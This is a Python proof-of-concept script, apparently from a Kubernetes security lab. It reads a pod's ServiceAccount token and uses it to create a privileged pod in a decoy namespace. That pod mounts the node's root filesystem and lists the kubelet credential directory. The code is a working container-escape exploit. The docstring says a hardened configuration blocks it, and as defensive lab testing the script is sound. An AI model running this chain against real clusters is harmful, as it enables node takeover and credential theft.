"""Use the pod's ServiceAccount token to create a pod in another namespace.

To show real impact (not just that creation is allowed), the created pod is privileged and mounts
the node's root filesystem at /host, so its command can read the node's own files. In the hardened
overlay this never gets this far: there is no token, `can-i create pods` is `no`, and the namespace's
Pod Security `restricted` would reject a privileged hostPath pod anyway.
"""

import httpx

SA_DIR = "/var/run/secrets/kubernetes.io/serviceaccount"
URL = "https://kubernetes.default.svc/api/v1/namespaces/ai-lab-decoy/pods"

# Printed by the pod to prove it reached the node's filesystem through the hostPath mount.
NODE_PROOF = (
    'echo "attacker pod on node $(cat /host/etc/hostname) as uid $(id -u); '
    'hostPath mounts the node root at /host"; '
    'echo "--- node root filesystem (container escape to the node) ---"; ls /host; '
    'echo "--- node OS ---"; head -n1 /host/etc/os-release; '
    'echo "--- kubelet data dir, where node credentials live ---"; '
    "ls /host/var/lib/kubelet 2>/dev/null | head; sleep 3600"
)

with open(f"{SA_DIR}/token") as f:
    token = f.read()

pod = {
    "apiVersion": "v1",
    "kind": "Pod",
    "metadata": {"name": "attack-poc", "namespace": "ai-lab-decoy"},
    "spec": {
        "containers": [
            {
                "name": "poc",
                "image": "busybox:1.37.0",
                "command": ["sh", "-c", NODE_PROOF],
                # Privileged + host root mount = full read of the node's filesystem from a web-app token.
                "securityContext": {"privileged": True},
                "volumeMounts": [{"name": "host", "mountPath": "/host"}],
            }
        ],
        "volumes": [{"name": "host", "hostPath": {"path": "/"}}],
    },
}

r = httpx.post(
    URL, headers={"Authorization": f"Bearer {token}"}, json=pod, verify=f"{SA_DIR}/ca.crt"
)
print("POST", URL)
print(r.status_code)
print(r.text)
